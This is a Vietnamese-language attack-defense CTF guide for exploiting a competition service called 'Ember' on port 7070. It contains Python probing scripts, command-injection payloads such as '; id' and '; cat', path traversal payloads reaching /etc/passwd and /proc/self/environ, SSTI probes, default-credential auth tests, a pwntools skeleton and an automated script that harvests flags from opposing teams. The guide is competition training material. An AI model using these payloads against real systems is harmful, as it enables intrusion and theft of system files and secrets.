# Ember (7070) — Hướng dẫn viết script khai thác

> **Phạm vi và nguyên tắc:** chỉ dùng trong A-D với Ember của đội khác; chỉ đọc flag, không sửa/xoá dữ liệu, không restart/crash service, không DoS/flood. Test payload trên môi trường local trước khi gửi tới đội khác. Không dùng AI/LLM trong giờ thi. Ember **có flag tấn công**: mục tiêu chính là đọc flag nhanh, nộp ngay trước khi hết tick.

---

## 1. Mục tiêu khai thác Ember

- Hiểu giao thức TCP dòng lệnh, banner, prompt, bảng lệnh (`HELP`).
- Tìm lỗi theo thứ tự ưu tiên: command injection / argument injection → path traversal/đọc file → SSTI/eval → deserialization → auth bypass/logic → buffer overflow/format string (nếu binary C).
- Lấy thông tin credential/hostname/port/dữ liệu `ref` để đi tiếp Depot/Vault (Lateral Movement).
- Khi có exploit ổn định, chạy tự động cho 6 đối thủ mỗi tick, gom flag và nộp bằng `scripts/submit_flags.py`.

---

## 2. Bộ khung giao tiếp TCP

```python
import re
import socket
import time

FLAG_RE = re.compile(r"W1\{[^{}\r\n]+\}")


def recv_for(sock: socket.socket, wait: float = 0.8, max_bytes: int = 65536) -> bytes:
    sock.settimeout(wait)
    out = b""
    while len(out) < max_bytes:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        except OSError:
            break
        if not chunk:
            break
        out += chunk
    return out


def tcp_session(host: str, port: int, lines: list[str],
                wait: float = 0.8, timeout: float = 5.0) -> tuple[str, str]:
    """Kết nối, đọc banner, gửi từng dòng và trả về (banner, toàn bộ phản hồi)."""
    banner = b""
    outputs = []
    with socket.create_connection((host, port), timeout=timeout) as s:
        banner = recv_for(s, 0.5)
        for line in lines:
            s.sendall((line + "\n").encode())
            time.sleep(0.05)
            outputs.append(recv_for(s, wait))
    return banner.decode("utf-8", "replace"), b"".join(outputs).decode("utf-8", "replace")


def extract_flag(text: str) -> str | None:
    m = FLAG_RE.search(text)
    return m.group(0) if m else None
```

Kiểm tra ban đầu trên local trước, sau đó mới tới IP đội khác; giữ `wait` đủ lớn để service kịp trả lời.

---

## 3. Trinh sát giao thức và bảng lệnh

```python
def recon(host: str, port: int = 7070):
    banner, out = tcp_session(host, port, ["HELP", "", "?", "STATUS", "LIST"])
    print("BANNER:", banner)
    print("RESP:", out[:2000])

    # Gửi lệnh không tồn tại để xem thông báo lỗi (thường lộ stack trace/path)
    _, err = tcp_session(host, port, ["NO_SUCH_COMMAND_123"])
    print("ERROR:", err[:1000])
```

- Ghi lại banner/prompt, danh sách lệnh, cú pháp, thông báo lỗi.
- Thử các lệnh phổ biến nếu `HELP` không đầy đủ: `STATUS`, `LIST`, `INFO`, `VERSION`, `PRODUCE`, `RUN`, `JOB`, `READ`, `GET`, `EXPORT`, `WHOAMI`, `AUTH`, `LOGIN`…
- Thử lệnh trước khi xác thực (nếu service có auth) để kiểm tra thiếu auth.

---

## 4. Command injection

### 4.1. Payload thử theo từng lệnh có tham số

Payload điển hình (thay `CMD` bằng lệnh đọc flag/kiểm tra an toàn như `id`, `echo MARK`, `cat <đường-dẫn-flag>`):

```python
INJECTION_PAYLOADS = [
    "; id",
    "| id",
    "&& id",
    "$(id)",
    "`id`",
    "x; echo MARK",
    "x$(echo MARK)",
    "x`echo MARK`",
    "x\nid",
    "x%0aid",
]
```

### 4.2. Script kiểm tra tự động một lệnh

```python
def probe_command_injection(host: str, port: int, command: str, payloads: list[str],
                            timeout: float = 5.0):
    hits = []
    for p in payloads:
        line = f"{command} {p}"
        try:
            _, out = tcp_session(host, port, [line], wait=0.8, timeout=timeout)
        except OSError as e:
            print("[!] lỗi kết nối:", e)
            continue
        is_hit = ("MARK" in out) or ("uid=" in out) or bool(FLAG_RE.search(out))
        print(f"{line[:60]!r} -> hit={is_hit} {out[:200]!r}")
        if is_hit:
            hits.append((line, out))
        time.sleep(0.1)
    return hits
```

- Với payload đọc flag trực tiếp, thay `; id` bằng `; cat <file>` khi biết đường dẫn từ source/tài liệu.
- Blind command injection: đo thời gian phản hồi với `; sleep 2` (chỉ trên local trước; tránh gửi nhiều lần lên remote).
- Không gửi payload phá hoại (`rm`, `kill`, `shutdown`, ghi đè file) tới service đối thủ.

---

## 5. Path traversal / đọc file

```python
TRAVERSAL_PAYLOADS = [
    "../flag.txt",
    "../../flag.txt",
    "../../../flag.txt",
    "../../../../etc/passwd",
    "....//....//flag.txt",
    "..%2fflag.txt",
    "..%252fflag.txt",
    "/etc/passwd",
    "/proc/self/environ",
]
```

Sử dụng với các lệnh đọc file/template/export tùy protocol:

```python
def probe_path_traversal(host: str, port: int, command: str, payloads: list[str]):
    results = []
    for p in payloads:
        line = f"{command} {p}"
        try:
            _, out = tcp_session(host, port, [line], wait=0.8)
        except OSError as e:
            print("[!] lỗi kết nối:", e)
            continue
        flag = extract_flag(out)
        print(f"{line[:60]!r} -> {out[:200]!r}")
        if flag:
            results.append((line, flag))
        time.sleep(0.08)
    return results
```

- Đường dẫn flag thật lấy từ source/tài liệu/compose của đề (ví dụ trong thư mục làm việc hoặc `/flag`, `/app/flag`…); không đoán mò quá nhiều.
- Thử thêm payload mã hoá khác nhau nếu service có decode/lọc `..`.

---

## 6. SSTI, eval, deserialization

```python
SSTI_PAYLOADS = ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{{config}}"]

def probe_ssti(host: str, port: int, command: str, payloads: list[str]):
    for p in payloads:
        _, out = tcp_session(host, port, [f"{command} {p}"], wait=0.8)
        hit = "49" in out
        print(f"{p!r} -> hit49={hit} {out[:150]!r}")
```

- Nếu thấy `49`, đọc source để xác định template engine và payload đọc file/flag phù hợp.
- Với deserialization (Python pickle/yaml): nếu service nhận dữ liệu base64/nhị phân, chuẩn bị payload local (tham khảo `03-Depot/Attack.md` mục deserialization) rồi gửi đúng lệnh/field mà source chỉ ra.
- Không thử payload phá hoại khi chưa hiểu service.

---

## 7. Kiểm tra xác thực và lệnh ẩn

```python
def probe_auth(host: str, port: int, commands: list[str], tokens: list[str]):
    # 1) Gọi lệnh nhạy cảm trước khi AUTH
    for cmd in commands:
        _, out = tcp_session(host, port, [cmd], wait=0.8)
        print(f"pre-auth {cmd!r} -> {out[:200]!r}")

    # 2) Thử token rỗng/mặc định
    for tok in tokens:
        lines = ["AUTH " + tok, commands[0] if commands else "STATUS"]
        _, out = tcp_session(host, port, lines, wait=0.8)
        print(f"token={tok!r} -> {out[:200]!r}")
```

- Thử các lệnh đặc quyền khi chưa xác thực: `ADMIN`, `DEBUG`, `EXEC`, `DUMP`, `ENV`, `RESET`…
- Thử tài khoản mặc định nếu source có logic login: `admin/admin`, `guest/guest`, `root/root`, token rỗng.
- Quan sát thông báo lỗi khác nhau giữa token sai/đúng để suy luận logic kiểm tra.

---

## 8. Binary exploitation (nếu Ember là binary C/C++)

Chỉ thực hiện sau khi đã kiểm tra các lỗi logic/injection ở trên và có binary local để phân tích.

```bash
file ember
checksec --file=ember
strings -n 6 ember | head -100
objdump -d -M intel ember | less
# Hoặc mở trong Ghidra
```

Khung pwntools sau khi đã xác định offset bằng cyclic local:

```python
from pwn import *

context.binary = elf = ELF("./ember", checksec=False)
# context.log_level = "debug"

def exploit(host: str, port: int):
    io = remote(host, port)
    # Ghi lại banner/prompt nếu cần
    # io.recvuntil(b"> ")
    payload = b"A" * 0  # thay offset thật từ cyclic/pattern local
    # payload = flat({offset: p64(win_addr)})
    io.sendline(payload)
    data = io.recvrepeat(1)
    io.close()
    return data.decode("utf-8", "replace")
```

- Tìm offset bằng `cyclic(200)`/`cyclic_find(...)` trên local, xác định hàm `win`/hàm đọc flag qua `objdump`/Ghidra.
- Kiểm tra kỹ payload trên local trước; **không gửi payload gây crash** tới service đội khác vì vi phạm quy chế và mất SLA của họ có thể quy trách nhiệm.
- Nếu khó quá, ưu tiên quay lại các lỗi command injection/path traversal đơn giản.

---

## 9. Script chạy tự động nhiều đội (mẫu)

```python
#!/usr/bin/env python3
"""Khung chạy exploit Ember cho nhiều đội — chỉ đọc flag, giới hạn tần suất."""
import re, socket, time

FLAG_RE = re.compile(r"W1\{[^{}\r\n]+\}")
TARGETS = [f"10.60.{i}.10" for i in range(1, 8)]   # loại đội mình khi chạy
SELF_IP = "10.60.X.10"                              # đổi thành IP đội mình
PORT = 7070

def recv_for(s, wait=0.8):
    s.settimeout(wait)
    out = b""
    while True:
        try:
            d = s.recv(4096)
        except socket.timeout:
            break
        if not d:
            break
        out += d
    return out

def exploit_one(host: str) -> set[str]:
    flags = set()
    try:
        with socket.create_connection((host, PORT), timeout=4) as s:
            s.settimeout(0.5)
            try:
                s.recv(4096)                      # banner
            except socket.timeout:
                pass
            # Thay bằng payload/lệnh đã kiểm chứng từ source thật:
            payloads = ["HELP"]
            for line in payloads:
                s.sendall((line + "\n").encode())
                time.sleep(0.1)
                data = recv_for(s, 0.8).decode("utf-8", "replace")
                flags.update(FLAG_RE.findall(data))
    except OSError as e:
        print(f"[!] {host}: {e}")
    return flags

if __name__ == "__main__":
    all_flags = set()
    for host in TARGETS:
        if host == SELF_IP:
            continue
        got = exploit_one(host)
        print(host, sorted(got))
        all_flags.update(got)
        time.sleep(0.2)
    with open("flags_ember.txt", "w", encoding="utf-8") as f:
        for fl in sorted(all_flags):
            f.write(fl + "\n")
    print("Tổng flag:", len(all_flags))
```

Sau khi có file flag, nộp ngay:

```bash
python3 scripts/submit_flags.py --file flags_ember.txt
```

---

## 10. Trình tự thao tác và ghi chú

1. Đọc source/tài liệu Ember thật để biết bảng lệnh, parser, vị trí flag, đường dẫn file.
2. Kết nối thử local/đội mình để xem banner, `HELP`, phản hồi lỗi.
3. Thử lần lượt theo thứ tự ưu tiên: command injection → path traversal/đọc file → SSTI/eval → deserialization → auth bypass → binary.
4. Khi tìm được payload đọc flag, kiểm tra trên local/đội mình trước, rồi chạy cho 6 đối thủ; gom flag duy nhất vào file theo round.
5. Nộp ngay trước khi hết tick bằng `scripts/submit_flags.py`; xử lý `OLD` bằng cách lấy flag mới ở round sau, `DUP` bỏ qua.
6. Không gửi payload làm crash/treo service đối thủ; không sửa/xoá dữ liệu; không chia sẻ flag/exploit ra ngoài đội.
